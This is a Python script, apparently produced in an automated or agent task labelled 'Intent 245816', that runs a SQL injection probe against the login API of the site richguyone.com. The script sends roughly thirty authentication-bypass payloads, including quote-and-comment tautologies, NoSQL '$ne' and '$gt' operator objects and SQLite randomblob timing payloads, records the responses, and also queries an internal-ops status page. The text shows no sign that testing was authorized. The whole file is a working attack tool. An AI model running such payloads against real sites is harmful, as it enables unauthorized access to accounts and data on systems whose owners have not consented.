#!/usr/bin/env python3
"""Intent 245816: SQLi probe of richguyone.com portal POST /api/auth (login)."""
import json, time, urllib.request, urllib.error, datetime

BASE = "https://richguyone.com"
URL = BASE + "/api/auth"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

def post(payload, timeout=25):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(URL, data=body, method="POST", headers={
        "Content-Type": "application/json",
        "Accept": "application/json",
        "Origin": BASE,
        "Referer": BASE + "/",
        "User-Agent": UA,
    })
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read()
            return r.status, round(time.time()-t0, 2), b[:600].decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        b = e.read()
        return e.code, round(time.time()-t0, 2), b[:600].decode("utf-8", "replace")
    except Exception as e:
        return 0, round(time.time()-t0, 2), repr(e)[:200]

def get(path, timeout=25):
    req = urllib.request.Request(BASE + path, method="GET", headers={"User-Agent": UA, "Accept": "*/*"})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read()
            return r.status, round(time.time()-t0, 2), b[:300].decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, round(time.time()-t0, 2), e.read()[:300].decode("utf-8", "replace")
    except Exception as e:
        return 0, round(time.time()-t0, 2), repr(e)[:200]

print("START", datetime.datetime.utcnow().isoformat(), flush=True)
st, dt, b = get("/internal-ops/status")
print("STATUS_EP", st, dt, b[:200].replace("\n", " "), flush=True)

tests = [
    ("baseline_unknown", {"username": "nosuchuser_zzz_245816", "password": "x"}),
    ("baseline_admin", {"username": "admin", "password": "x"}),
    ("baseline_opsbot", {"username": "ops_sync_bot", "password": "x"}),
    ("u_admin--", {"username": "admin' --", "password": "x"}),
    ("u_admin--nospace", {"username": "admin'--", "password": "x"}),
    ("u_admin_or11_1", {"username": "admin' OR '1'='1' --", "password": "x"}),
    ("u_admin_or11_2", {"username": "admin' OR '1'='1'--", "password": "x"}),
    ("u_or11", {"username": "' OR 1=1 --", "password": "x"}),
    ("u_or_or11", {"username": "' OR '1'='1' --", "password": "x"}),
    ("u_or_or11c", {"username": "' OR '1'='1' -- ", "password": "x"}),
    ("u_dq_or", {"username": '" OR "1"="1" --', "password": "x"}),
    ("u_admin_comment", {"username": "admin'/*", "password": "x"}),
    ("u_admin_paren", {"username": "admin') --", "password": "x"}),
    ("u_admin_paren2", {"username": "admin')) --", "password": "x"}),
    ("u_admin_semi", {"username": "admin'; --", "password": "x"}),
    ("u_opsbot_or", {"username": "ops_sync_bot' OR '1'='1' --", "password": "x"}),
    ("u_sqlite_taut1", {"username": "admin' AND '1'='1' --", "password": "x"}),
    ("u_sqlite_false", {"username": "admin' AND '1'='2' --", "password": "x"}),
    ("u_sqlite_orpipe", {"username": "admin'||'1'=='1' --", "password": "x"}),
    ("u_or_line", {"username": "' OR 1=1/*", "password": "x"}),
    ("p_admin_or11", {"username": "admin", "password": "' OR '1'='1' --"}),
    ("p_admin_or11b", {"username": "admin", "password": "' OR '1'='1"}),
    ("p_admin_or11c", {"username": "admin", "password": "x' OR '1'='1' --"}),
    ("p_opsbot_or11", {"username": "ops_sync_bot", "password": "' OR '1'='1' --"}),
    ("nosql_ne_obj", {"username": {"$ne": None}, "password": {"$ne": None}}),
    ("nosql_gt_obj", {"username": {"$gt": ""}, "password": {"$gt": ""}}),
    ("timing_base", {"username": "admin", "password": "x"}),
    ("timing_sleep", {"username": "admin' AND 1=randomblob(500000000)--", "password": "x"}),
    ("timing_sleep2", {"username": "admin' AND 1=randomblob(500000000) AND '1'='1", "password": "x"}),
]

for name, payload in tests:
    st, dt, b = post(payload)
    print(name, "|", json.dumps(payload)[:120], "|", st, dt, "|", b.replace("\n", " ")[:300], flush=True)
    if st == 429:
        time.sleep(4)
    else:
        time.sleep(0.8)

print("END", datetime.datetime.utcnow().isoformat(), flush=True)
